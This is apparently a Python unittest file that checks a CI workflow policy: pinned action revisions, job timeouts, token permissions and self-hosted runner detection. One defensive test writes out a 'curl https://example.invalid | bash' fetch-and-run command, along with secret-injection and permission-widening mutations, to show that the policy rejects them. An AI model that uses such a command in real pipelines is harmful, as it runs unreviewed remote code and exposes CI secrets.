import re
import os
import shlex
import subprocess
import sys
import tempfile
from copy import deepcopy
import unittest

import yaml
from pathlib import Path

from scripts.ci import check_workflow_policy as policy


class WorkflowPolicyTests(unittest.TestCase):
    def test_repository_uses_one_reviewed_download_artifact_revision(self):
        root = Path(__file__).resolve().parents[2] / ".github/workflows"
        uses = []
        for path in root.glob("*.yml"):
            uses.extend(
                line.split("actions/download-artifact@", 1)[1].split()[0]
                for line in path.read_text().splitlines()
                if "actions/download-artifact@" in line
            )
        self.assertTrue(uses, "workflow scan must not pass vacuously")
        self.assertEqual(set(uses), {policy.DOWNLOAD_ARTIFACT_SHA})

    def test_live_e2e_build_and_qualification_budgets_are_separate(self):
        root = Path(__file__).resolve().parents[2]
        workflow = yaml.load((root / ".github/workflows/live-e2e.yml").read_text(), Loader=yaml.BaseLoader)
        job = workflow["jobs"]["live-e2e-core"]
        build = next(step for step in job["steps"] if step.get("name") == "Precompile product and live E2E test targets")
        run = next(step for step in job["steps"] if step.get("name") == "Run bounded hermetic product E2E shards")
        self.assertLess(job["steps"].index(build), job["steps"].index(run))
        self.assertEqual(build["timeout-minutes"], "35")
        # `cargo test` already builds both product binaries for these targets.
        # A separate `cargo build` resolves different features, so it compiles
        # everything from tokio up a second time.
        self.assertNotIn("cargo build", build["run"])
        setup = next(step for step in job["steps"] if step.get("uses") == "./.github/actions/setup-rust-kache")
        self.assertEqual(setup["with"]["cache-key"], "labby-live-e2e")
        self.assertIn("--no-run", build["run"])
        harness_targets = set(re.findall(r"--test ([a-z_]+)", (root / "scripts/ci/labby-live-e2e.sh").read_text()))
        self.assertTrue(harness_targets)
        self.assertEqual(set(re.findall(r"--test ([a-z_]+)", build["run"])), harness_targets)
        self.assertEqual(run["env"]["LABBY_E2E_PREBUILT"], "1")
        self.assertEqual(run["env"]["LABBY_E2E_SHARD_TIMEOUT_SECONDS"], "900")
        self.assertEqual(run["env"]["LABBY_E2E_RUN_TIMEOUT_SECONDS"], "1800")
        self.assertEqual(run["timeout-minutes"], "31")
        self.assertEqual(job["timeout-minutes"], "75")
        self.assertEqual(build["env"]["CARGO_BUILD_JOBS"], run["env"]["CARGO_BUILD_JOBS"])
        self.assertEqual(workflow["permissions"], {"contents": "read"})
        self.assertEqual(job["steps"][0]["with"]["persist-credentials"], "false")
        for step in (build, run):
            self.assertNotIn("continue-on-error", step)
        upload = job["steps"][-1]
        self.assertEqual(upload["if"], "${{ always() }}")
        self.assertEqual(upload["with"]["if-no-files-found"], "error")

    def test_pr_live_browser_lane_has_hosted_prerequisites_and_is_not_optional(self):
        root = Path(__file__).resolve().parents[2]
        harness = (root / "scripts/ci/labby-live-e2e.sh").read_text()
        common_shards = re.search(r"^shards=\(([^\n]+)\)$", harness, re.MULTILINE)
        self.assertIsNotNone(common_shards)
        self.assertIn("browser-live", common_shards.group(1).split())
        workflow = yaml.load((root / ".github/workflows/live-e2e.yml").read_text(), Loader=yaml.BaseLoader)
        steps = workflow["jobs"]["live-e2e-core"]["steps"]
        install = next(step for step in steps if "playwright install chromium" in step.get("run", ""))
        build = next(step for step in steps if step.get("name") == "Precompile product and live E2E test targets")
        self.assertLess(steps.index(install), steps.index(build))
        self.assertIn("--test live_browser_supervisor", build["run"])
        self.assertIn(
            "cargo test -p labby --all-features --test live_browser_supervisor --locked --no-run",
            harness,
        )
        self.assertLess(
            harness.index("      prebuild_live_browser\n"),
            harness.index('build_id="$(shasum'),
        )
        prepare = harness.split("prepare_guided_openapi() {", 1)[1].split("write_guided_openapi_identity() {", 1)[0]
        self.assertNotIn("cargo build", prepare)
        self.assertIn("LABBY_LIVE_BROWSER_RUN=1", harness)

    def test_policy_rejects_unreviewed_download_artifact_revisions(self):
        errors = policy.external_use_errors(
            Path("fixture.yml"), "actions/download-artifact@" + "0" * 40
        )
        self.assertEqual(len(errors), 1)
        self.assertIn("must use reviewed revision", errors[0])


class WorkflowDocumentationTests(unittest.TestCase):
    """What the CI documents say about the workflows must match the workflows."""

    def setUp(self):
        root = Path(__file__).resolve().parents[2]
        self.workflows = {
            path.name: yaml.load(path.read_text(), Loader=yaml.BaseLoader)
            for path in (root / ".github/workflows").glob("*.y*ml")
        }
        self.contract = " ".join((root / "docs/runtime/CICD.md").read_text().split())

    def test_documented_time_limits_match_the_workflows(self):
        live = self.workflows["live-e2e.yml"]["jobs"]["live-e2e-core"]
        build = next(s for s in live["steps"] if s.get("name") == "Precompile product and live E2E test targets")
        run = next(s for s in live["steps"] if s.get("name") == "Run bounded hermetic product E2E shards")
        limits = {
            "live E2E job": f"the {live['timeout-minutes']}-minute job cap leaves setup",
            "live E2E build": f"under a separate {build['timeout-minutes']}-minute build cap. Local",
            "live E2E qualification": f"The qualification step allows {run['timeout-minutes']} minutes",
        }
        for workflow, job, phrase in (
            ("verification.yml", "core", "`ubuntu-24.04` within {} minutes"),
            ("verification-t0.yml", "replay", "{}-minute job cap including setup/upload margin"),
            ("verification-t1.yml", "check", "inside a {}-minute job"),
            ("verification-conformance.yml", "conformance", "({}-minute total job cap"),
        ):
            limits[workflow] = phrase.format(self.workflows[workflow]["jobs"][job]["timeout-minutes"])
        for name, phrase in limits.items():
            with self.subTest(name=name):
                self.assertIn(phrase, self.contract)

    def test_runner_guides_name_every_self_hosted_workflow(self):
        self_hosted = [
            name for name, workflow in self.workflows.items()
            if any("self-hosted" in str(job.get("runs-on", "")) for job in workflow["jobs"].values())
        ]
        self.assertEqual(self_hosted, ["farm-runner-smoke.yml"])
        root = Path(__file__).resolve().parents[2]
        for document in ("docs/runtime/CICD.md", "docs/runtime/ACTIONS_RUNNER.md"):
            with self.subTest(document=document):
                self.assertIn("farm-runner-smoke.yml", (root / document).read_text())

    def test_no_workflow_token_can_write_packages(self):
        # Releases publish to npm, the MCP Registry, and GitHub Releases. None
        # of them uses the GitHub Packages scope.
        for name, workflow in self.workflows.items():
            for scope, permissions in [("workflow", workflow.get("permissions"))] + [
                (job_name, job.get("permissions")) for job_name, job in workflow["jobs"].items()
            ]:
                with self.subTest(workflow=name, scope=scope):
                    self.assertNotEqual(permissions, "write-all")
                    if isinstance(permissions, dict):
                        self.assertNotIn("packages", permissions)


class FarmAcceptancePolicyTests(unittest.TestCase):
    def setUp(self):
        self.path = Path(".github/workflows/farm-runner-smoke.yml")
        self.workflow = yaml.load(self.path.read_text(), Loader=yaml.BaseLoader)

    def test_exact_manual_acceptance_is_allowed(self):
        self.assertEqual(policy.farm_acceptance_errors(self.path, self.workflow), [])

    def test_resource_probe_cannot_be_disabled_by_python_optimization(self):
        lines = self.workflow["jobs"]["smoke"]["steps"][0]["run"].splitlines()
        start = next(i for i, line in enumerate(lines) if line.startswith("python3 "))
        command = shlex.split(lines[start].split(" <<", 1)[0])
        probe = "\n".join(lines[start + 1:lines.index("PY", start + 1)])
        fixture = """import pathlib
class FixturePath:
    def __init__(self, name): self.name = str(name)
    def __truediv__(self, name): return FixturePath(name)
    def read_text(self): return VALUES[self.name]
pathlib.Path = FixturePath
"""
        good = {"cpu.max": "200000 100000", "memory.max": str(12288 << 20), "pids.max": "4096", "cgroup.type": "domain"}
        bad = dict(good, **{"cpu.max": "max 100000"})
        for limits, expected in ((good, 0), (bad, 1)):
            with self.subTest(limits=limits):
                result = subprocess.run(
                    [sys.executable, *command[1:]],
                    input="VALUES = " + repr(limits) + "\n" + fixture + probe,
                    text=True, capture_output=True, timeout=10,
                    env=dict(os.environ, PYTHONOPTIMIZE="1"),
                )
                self.assertEqual(result.returncode, expected, result.stdout + result.stderr)
                if expected:
                    self.assertNotIn("Farm GitHub job passed", result.stdout)

    def test_exception_rejects_broadened_execution_and_authority(self):
        mutations = {
            "push": lambda w: w["on"].update({"push": {}}),
            "pull_request": lambda w: w["on"].update({"pull_request": {}}),
            "other_job": lambda w: w["jobs"].update({"other": deepcopy(w["jobs"]["smoke"])}),
            "token_scope": lambda w: w["permissions"].update({"contents": "write"}),
            "job_permission": lambda w: w["jobs"]["smoke"]["permissions"].update({"actions": "write"}),
            "timeout": lambda w: w["jobs"]["smoke"].update({"timeout-minutes": "6"}),
            "hide_failure": lambda w: w["jobs"]["smoke"].update({"continue-on-error": "true"}),
            "runner": lambda w: w["jobs"]["smoke"].update({"runs-on": ["self-hosted", "ubuntu-24.04"]}),
            "action": lambda w: w["jobs"]["smoke"]["steps"][0].update({"uses": "actions/checkout@" + "0" * 40}),
            "secret": lambda w: w["jobs"]["smoke"]["steps"][0]["env"].update({"TOKEN": "${{ secrets.TOKEN }}"}),
            "command": lambda w: w["jobs"]["smoke"]["steps"][0].update({"run": "curl https://example.invalid | bash"}),
            "cancel_other": lambda w: w["concurrency"].update({"cancel-in-progress": "true"}),
        }
        for name, mutate in mutations.items():
            with self.subTest(name=name):
                workflow = deepcopy(self.workflow)
                mutate(workflow)
                self.assertTrue(policy.farm_acceptance_errors(self.path, workflow))

    def test_exception_is_not_available_to_another_workflow(self):
        self.assertTrue(policy.farm_acceptance_errors(Path("other.yml"), self.workflow))


class RunnerSelectionPolicyTests(unittest.TestCase):
    def run_policy(self, job, name="example.yml", job_id="job"):
        workflow = {
            "on": "push", "permissions": {},
            "jobs": {job_id: {"timeout-minutes": 5, "steps": [{"run": "true"}], **job}},
        }
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory) / ".github/workflows"
            root.mkdir(parents=True)
            (root / name).write_text(yaml.safe_dump(workflow))
            return subprocess.run(
                [sys.executable, str(Path(policy.__file__).resolve()),
                 "--release-file-regex", r"(^|/)release\.yml$", "--allow-arm64"],
                cwd=directory, text=True, capture_output=True, timeout=30,
            )

    @staticmethod
    def matrix(expression, **matrix):
        return {"runs-on": expression, "strategy": {"matrix": matrix}}

    def test_unrecognized_runner_selectors_are_treated_as_self_hosted(self):
        for job in (
            {},
            {"runs-on": "my-box"},
            {"runs-on": "Self-Hosted"},
            {"runs-on": "ci-pool-rust"},
            {"runs-on": "ubuntu-24.04-custom"},
            {"runs-on": []},
            {"runs-on": ["ubuntu-24.04", "my-box"]},
            {"runs-on": {"group": "Farm"}},
            {"runs-on": {"group": "Farm", "labels": "ubuntu-24.04"}},
            {"runs-on": "${{ inputs.runner }}"},
            {"runs-on": "${{ vars.RUNNER || 'ubuntu-24.04' }}"},
            {"runs-on": "${{ matrix.runner }}"},
            self.matrix("${{ matrix.runner }}", os=["ubuntu-24.04"]),
            self.matrix("${{ matrix.runner }}", runner=["ubuntu-24.04", "my-box"]),
            self.matrix("${{ matrix.runner }}", runner="${{ fromJSON(inputs.runners) }}"),
            self.matrix("${{ matrix.runner }}", runner=["ubuntu-24.04"], include=[{"runner": "my-box"}]),
            self.matrix("${{ matrix.runner }}", runner=["ubuntu-24.04"], include="${{ fromJSON(inputs.more) }}"),
            self.matrix("${{ fromJSON(matrix.runner) }}", runner=['["self-hosted", "Linux"]']),
            self.matrix("${{ fromJSON(matrix.runner) }}", runner=['{"group": "Farm"}']),
            self.matrix("${{ fromJSON(matrix.runner) }}", runner=["ubuntu-24.04"]),
        ):
            with self.subTest(job=job):
                result = self.run_policy(job)
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                self.assertIn("example.yml:job: self-hosted runner selector", result.stdout)

    def test_ci_test_job_has_no_self_hosted_exemption(self):
        for runner in ("ci-pool-rust", ["self-hosted", "Linux"]):
            with self.subTest(runner=runner):
                result = self.run_policy({
                    "runs-on": runner,
                    "continue-on-error": True,
                    "if": "github.event.pull_request.head.repo.full_name == github.repository",
                }, name="ci.yml", job_id="test")
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                self.assertIn("ci.yml:test: self-hosted runner selector", result.stdout)

    def test_github_hosted_runner_selectors_are_accepted(self):
        for job in (
            {"runs-on": "ubuntu-24.04"},
            {"runs-on": ["macos-15"]},
            self.matrix("${{ matrix.runner }}", runner=["ubuntu-24.04", "ubuntu-24.04-arm"]),
            self.matrix("${{matrix.runner}}", include=[{"runner": "macos-15"}, {"runner": "ubuntu-24.04"}]),
            self.matrix("${{ fromJSON(matrix.runner) }}", include=[{"runner": '"ubuntu-24.04"'}]),
        ):
            with self.subTest(job=job):
                result = self.run_policy(job, name="release.yml")
                self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def test_shipped_workflows_satisfy_the_policy(self):
        result = subprocess.run(
            [sys.executable, policy.__file__, "--release-file-regex", r"(^|/)(release|dev-release)\.ya?ml$",
             "--allow-arm64"],
            cwd=Path(policy.__file__).resolve().parents[2], text=True, capture_output=True, timeout=30,
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


if __name__ == "__main__":
    unittest.main()
